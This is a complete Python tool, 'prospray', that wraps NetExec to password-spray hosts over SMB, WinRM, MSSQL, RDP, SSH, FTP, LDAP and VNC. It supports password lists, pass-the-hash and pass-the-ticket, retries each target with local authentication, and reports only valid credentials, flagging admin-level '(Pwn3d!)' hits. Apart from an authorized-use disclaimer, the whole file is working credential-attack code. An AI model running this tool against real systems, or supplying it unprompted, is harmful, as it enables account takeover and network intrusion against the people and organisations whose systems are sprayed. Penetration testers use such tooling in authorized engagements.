#!/usr/bin/env python3
"""
prospray - A password spraying wrapper around NetExec (nxc).

Authorized security testing tool. Use only against systems you are
explicitly authorized to test.

It drives NetExec across multiple protocols with a single invocation,
automatically re-tries the protocols that support local authentication
(SMB, WinRM, MSSQL) both with domain auth and with --local-auth, and
filters/formats the output so that, by default, only confirmed valid
credentials are shown.

Credits:
  - NetExec (https://github.com/Pennyw0rth/NetExec) by Pennyw0rth and
    contributors - does all the real protocol auth work this tool wraps.
  - Approach/idea inspired by nxc_spray (https://github.com/e-nzym3/nxc_spray)
    by e-nzym3.
"""

import argparse
import os
import shutil
import subprocess
import sys
import tempfile
import re
from dataclasses import dataclass, field

# ----------------------------------------------------------------------------
# Config
# ----------------------------------------------------------------------------

# Protocols nxc supports that we spray by default.
ALL_PROTOCOLS = ["smb", "winrm", "mssql", "rdp", "ssh", "ftp", "ldap", "vnc"]

# Protocols that have a meaningful local-auth mode (no domain required).
# We run these once normally and once again with --local-auth.
LOCAL_AUTH_PROTOCOLS = {"smb", "winrm", "mssql"}

# Which credential kinds each protocol's NetExec module actually implements.
# Verified against NetExec's source (nxc/protocols/<proto>.py):
#   - every protocol accepts a plain password.
#   - hash_login() (NTLM pass-the-hash) only exists for smb/winrm/mssql/rdp/ldap.
#   - kerberos_login() (ticket/-k, AES key) only exists for smb/mssql/rdp/ldap
#     (winrm has no kerberos support in NetExec despite the flag showing in -h).
#   - ssh/ftp/vnc only ever implement plaintext_login() - password only.
PROTOCOL_CRED_SUPPORT = {
    "smb":   {"password", "hash", "ticket"},
    "winrm": {"password", "hash"},
    "mssql": {"password", "hash", "ticket"},
    "rdp":   {"password", "hash", "ticket"},
    "ldap":  {"password", "hash", "ticket"},
    "ssh":   {"password"},
    "ftp":   {"password"},
    "vnc":   {"password"},
}

NXC_BIN = shutil.which("nxc") or shutil.which("netexec") or "nxc"

# ANSI colors (disabled automatically if stdout is not a tty)
class C:
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    CYAN = "\033[96m"
    RED = "\033[91m"
    BOLD = "\033[1m"
    RESET = "\033[0m"

    @staticmethod
    def off():
        for attr in ("GREEN", "YELLOW", "CYAN", "RED", "BOLD", "RESET"):
            setattr(C, attr, "")


if not sys.stdout.isatty():
    C.off()

# Regex to catch a successful-auth line from nxc's protocol modules.
# Typical nxc success line:
#   SMB   10.10.10.10  445  DC01  [+] CONTOSO.LOCAL\jdoe:Summer2024! (Pwn3d!)
#   SSH   10.10.10.10  22   10.10.10.10  [+] jdoe:Summer2024!  Linux - Shell access!
# The "[+] domain\user:secret" / "[+] user:secret" token is always the first
# whitespace-delimited chunk right after "[+]"; anything after it (Pwn3d!,
# shell-access notes, etc.) is protocol-specific extra info we fold into a
# clean summary instead of dumping verbatim.
SUCCESS_RE = re.compile(
    r"^(?P<proto>\S+)\s+\S+\s+\S+\s+\S+\s+\[\+\]\s+(?P<cred>\S+)(?P<rest>.*)$"
)
# Lines that are pure informational banners (host/OS fingerprint), not
# attempt results - these always start with [*] and we never show them
# unless -v is given, and even then we don't dump nxc's raw text, only
# our own progress line.
FAIL_MARK = "[-]"
SUCCESS_MARK = "[+]"


@dataclass
class Credential:
    """Normalized credential arguments to hand to nxc."""
    kind: str  # "password" | "hash" | "ticket"
    value: str  # literal value or path to a file (nxc auto-detects files)
    display: str  # human readable label for reporting


@dataclass
class Hit:
    protocol: str
    local_auth: bool
    cred_display: str
    raw_line: str


def build_credential(args) -> Credential:
    if args.password is not None:
        return Credential("password", args.password, f"password='{args.password}'")
    if args.password_list is not None:
        return Credential("password", args.password_list, f"password-list={args.password_list}")
    if args.hash is not None:
        return Credential("hash", args.hash, f"hash={args.hash}")
    if args.ticket is not None:
        return Credential("ticket", args.ticket, f"ticket(ccache)={args.ticket}")
    raise SystemExit("internal error: no credential selected")


def build_username_args(args):
    """Return the -u argument value (nxc auto-detects files vs literals)."""
    if args.user is not None:
        return ["-u", args.user]
    if args.userlist is not None:
        return ["-u", args.userlist]
    return []


def build_cred_args(cred: Credential):
    if cred.kind == "password":
        return ["-p", cred.value]
    if cred.kind == "hash":
        return ["-H", cred.value]
    if cred.kind == "ticket":
        # Ticket (pass-the-ticket / Kerberos ccache). nxc reads the ccache
        # path from KRB5CCNAME and uses -k to force kerberos auth.
        return ["-k"]
    raise SystemExit("internal error: unknown credential kind")


def build_nxc_command(protocol, target, args, cred: Credential, local_auth: bool):
    cmd = [NXC_BIN, protocol, target]
    cmd += build_username_args(args)
    cmd += build_cred_args(cred)
    if local_auth:
        cmd.append("--local-auth")
    if args.continue_on_success:
        cmd.append("--continue-on-success")
    if args.no_bruteforce:
        cmd.append("--no-bruteforce")
    if args.extra:
        cmd += args.extra
    return cmd


def run_one(protocol, target, args, cred: Credential, local_auth: bool, env):
    cmd = build_nxc_command(protocol, target, args, cred, local_auth)

    if args.verbose:
        mode = "local-auth" if local_auth else "domain/normal"
        sys.stderr.write(
            f"{C.CYAN}[verbose]{C.RESET} trying protocol={C.BOLD}{protocol}{C.RESET} "
            f"mode={mode} target={target}\n"
        )

    if args.dry_run:
        sys.stderr.write(f"{C.YELLOW}[dry-run]{C.RESET} {' '.join(cmd)}\n")
        return []

    try:
        proc = subprocess.run(
            cmd, capture_output=True, text=True, env=env, check=False
        )
    except FileNotFoundError:
        sys.stderr.write(
            f"{C.RED}[!] Could not find '{NXC_BIN}'. Is NetExec installed and on PATH?{C.RESET}\n"
        )
        sys.exit(1)

    hits = []
    for line in proc.stdout.splitlines():
        if SUCCESS_MARK in line:
            m = SUCCESS_RE.match(line.strip())
            if m:
                cred_display = m.group("cred")
                if "(Pwn3d!)" in (m.group("rest") or ""):
                    cred_display += " (Pwn3d!)"
                hits.append(
                    Hit(
                        protocol=protocol,
                        local_auth=local_auth,
                        cred_display=cred_display,
                        raw_line=line.strip(),
                    )
                )
            else:
                # [+] present but didn't match our expected shape - still
                # surface it, just without structured parsing.
                hits.append(
                    Hit(protocol=protocol, local_auth=local_auth,
                        cred_display=line.strip(), raw_line=line.strip())
                )

    if args.verbose and proc.returncode not in (0, None) and not hits:
        sys.stderr.write(
            f"{C.CYAN}[verbose]{C.RESET} protocol={protocol} mode="
            f"{'local-auth' if local_auth else 'domain/normal'} -> no valid creds\n"
        )

    # Safety net: some nxc protocol modules (observed: FTP) reuse the same
    # already-authenticated connection when --continue-on-success is set and
    # keep testing a password/hash LIST against a single user - every
    # password tried *after* the first real hit then gets falsely reported
    # as [+] too, without actually being re-checked. That's a NetExec-side
    # bug, not something we can fix upstream, so when that risky combo
    # (-c + a password/hash list) is in play we independently re-verify each
    # reported hit with a fresh, isolated nxc call before trusting it.
    if hits and args.continue_on_success and cred.kind in ("password", "hash") \
            and os.path.isfile(cred.value):
        verified = []
        for h in hits:
            if verify_hit(protocol, target, local_auth, cred.kind, h, env):
                verified.append(h)
            elif args.verbose:
                sys.stderr.write(
                    f"{C.YELLOW}[verbose]{C.RESET} discarded false-positive hit from "
                    f"protocol={protocol} (nxc connection-reuse artifact): {h.cred_display}\n"
                )
        hits = verified

    return hits


def verify_hit(protocol, target, local_auth, cred_kind, hit: "Hit", env) -> bool:
    """Re-check a single reported hit in total isolation (one fresh nxc call,
    no --continue-on-success, no list), to guard against protocol modules
    that falsely report later list entries as valid after an earlier real
    success on the same connection (see note in run_one)."""
    text = hit.cred_display.split(" (Pwn3d!")[0].strip()
    if ":" not in text:
        return True  # unexpected shape - can't safely re-check, trust it
    user_part, secret = text.split(":", 1)
    user_only = user_part.split("\\")[-1]
    if not user_only or not secret:
        return True
    cmd = [NXC_BIN, protocol, target, "-u", user_only]
    cmd += ["-H", secret] if cred_kind == "hash" else ["-p", secret]
    if local_auth:
        cmd.append("--local-auth")
    try:
        proc = subprocess.run(cmd, capture_output=True, text=True, env=env,
                               check=False, timeout=60)
    except (subprocess.TimeoutExpired, FileNotFoundError):
        return True  # verification itself failed to run - fail open, don't hide a possibly-real hit
    return any(SUCCESS_MARK in line for line in proc.stdout.splitlines())


def print_hit(h: Hit):
    tag = "LOCAL-AUTH" if h.local_auth else "DOMAIN"
    print(
        f"{C.GREEN}[+]{C.RESET} {C.BOLD}{h.protocol.upper():6}{C.RESET} "
        f"[{tag:10}] {h.cred_display}"
    )


def parse_args():
    p = argparse.ArgumentParser(
        prog="prospray",
        description="Password-spray a target across multiple protocols using NetExec (nxc).",
        epilog=(
            "Authorized testing only. By default only confirmed valid credentials are "
            "printed. Use -v for progress detail and -c to keep spraying after a hit."
        ),
    )
    p.add_argument("-t", "--target", required=True,
                    help="Target IP, hostname, CIDR, or a file of targets (passed to nxc).")

    ug = p.add_mutually_exclusive_group(required=True)
    ug.add_argument("-u", "--user", help="Single username.")
    ug.add_argument("-U", "--userlist", help="File containing usernames (one per line).")

    cg = p.add_mutually_exclusive_group(required=True)
    cg.add_argument("-p", "--password", help="Single password.")
    cg.add_argument("-P", "--password-list", help="File containing passwords (one per line).")
    cg.add_argument("-H", "--hash", help="NTLM hash or any other hash nxc accepts "
                                          "(LM:NT, single NT, AES key, etc.) - literal value or file.")
    cg.add_argument("-k", "--ticket", metavar="CCACHE_FILE",
                     help="Kerberos ticket (ccache file) for pass-the-ticket auth.")

    p.add_argument("-m", "--protocols",
                    help=f"Comma-separated list of protocols to spray. "
                         f"Default: all of [{','.join(ALL_PROTOCOLS)}]. Either way, "
                         f"protocols that can't use the chosen credential kind "
                         f"(e.g. a hash against ssh/ftp/vnc) are skipped automatically.")
    p.add_argument("-v", "--verbose", action="store_true",
                    help="Show which protocol/auth-mode is being attempted. "
                         "Does not reveal failed credential attempts.")
    p.add_argument("-c", "--continue-on-success", action="store_true",
                    help="Keep spraying remaining users/passwords even after a hit "
                         "(passes --continue-on-success to nxc).")
    p.add_argument("--no-bruteforce", action="store_true",
                    help="Pass --no-bruteforce to nxc (stop testing a user once one "
                         "password/hash from a list succeeds, instead of trying all "
                         "combinations). Only relevant with a password/hash list.")
    p.add_argument("--dry-run", action="store_true",
                    help="Print the nxc commands that would run, without executing them.")
    p.add_argument("--extra", nargs=argparse.REMAINDER,
                    help="Any extra raw arguments to pass straight through to nxc.")
    return p.parse_args()


def main():
    args = parse_args()

    if shutil.which(NXC_BIN) is None and not args.dry_run:
        sys.stderr.write(
            f"{C.RED}[!] '{NXC_BIN}' not found on PATH.{C.RESET} Install NetExec first, "
            f"e.g.:\n    pipx install netexec\n"
        )
        sys.exit(1)

    requested_protocols = ALL_PROTOCOLS
    explicit_selection = bool(args.protocols)
    if args.protocols:
        requested_protocols = [x.strip().lower() for x in args.protocols.split(",") if x.strip()]
        unknown = [r for r in requested_protocols if r not in ALL_PROTOCOLS]
        if unknown:
            sys.stderr.write(
                f"{C.RED}[!] Unknown protocol(s): {', '.join(unknown)}. "
                f"Valid: {', '.join(ALL_PROTOCOLS)}{C.RESET}\n"
            )
            sys.exit(1)

    cred = build_credential(args)

    # Set up environment for ticket-based auth (KRB5CCNAME points at the ccache)
    env = os.environ.copy()
    if cred.kind == "ticket":
        if not os.path.isfile(cred.value):
            sys.stderr.write(f"{C.RED}[!] Ticket file not found: {cred.value}{C.RESET}\n")
            sys.exit(1)
        env["KRB5CCNAME"] = os.path.abspath(cred.value)

    # Auto-optimize: drop protocols whose NetExec module can't actually use
    # this credential kind (e.g. NTLM hashes don't work against ssh/ftp/vnc,
    # Kerberos tickets don't work against winrm/ssh/ftp/vnc). This happens
    # whether or not -m was given, so a plain run "just does the right thing"
    # without anyone needing to know nxc's internals.
    supported = [p for p in requested_protocols if cred.kind in PROTOCOL_CRED_SUPPORT[p]]
    skipped = [p for p in requested_protocols if p not in supported]
    if skipped:
        sys.stderr.write(
            f"{C.YELLOW}[i] Skipping {', '.join(skipped)} - NetExec's module(s) for "
            f"{'that/those protocol(s)' if len(skipped) > 1 else 'that protocol'} "
            f"don't support {cred.kind}-based auth.{C.RESET}\n"
        )
    if not supported:
        sys.stderr.write(
            f"{C.RED}[!] None of the {'selected' if explicit_selection else 'default'} "
            f"protocols support {cred.kind}-based auth. Nothing to do.{C.RESET}\n"
        )
        sys.exit(1)
    protocols = supported

    if args.verbose:
        sys.stderr.write(
            f"{C.CYAN}[verbose]{C.RESET} target={args.target} "
            f"credential={cred.display} protocols={','.join(protocols)}\n"
        )

    all_hits = []
    for idx, protocol in enumerate(protocols):
        # Normal/domain run
        hits = run_one(protocol, args.target, args, cred, local_auth=False, env=env)
        for h in hits:
            print_hit(h)
        all_hits += hits

        # Local-auth re-run for protocols that support it (SMB, WinRM, MSSQL)
        if protocol in LOCAL_AUTH_PROTOCOLS:
            hits_la = run_one(protocol, args.target, args, cred, local_auth=True, env=env)
            for h in hits_la:
                print_hit(h)
            all_hits += hits_la

        # Always-on (even without -v) lightweight progress marker: just says
        # a protocol finished and what's next - no credential detail, no
        # failure noise, just "where are we" so a long spray isn't a black box.
        did_local = protocol in LOCAL_AUTH_PROTOCOLS
        finished_what = f"{protocol.upper()} (normal + local-auth)" if did_local else protocol.upper()
        if idx + 1 < len(protocols):
            next_protocol = protocols[idx + 1].upper()
            print(f"{C.YELLOW}[*] Finished {finished_what}, moving to next protocol: {next_protocol}{C.RESET}")
        else:
            print(f"{C.YELLOW}[*] Finished {finished_what}. Spray complete.{C.RESET}")

    if args.verbose:
        sys.stderr.write(
            f"{C.CYAN}[verbose]{C.RESET} done. {len(all_hits)} valid credential(s) found.\n"
        )

    if not all_hits and not args.dry_run:
        # Stay quiet by design in default/non-verbose mode: no noise for a
        # failed spray. In verbose mode we already said "0 found" above.
        if not args.verbose:
            pass

    sys.exit(0 if all_hits or args.dry_run else 1)


if __name__ == "__main__":
    main()
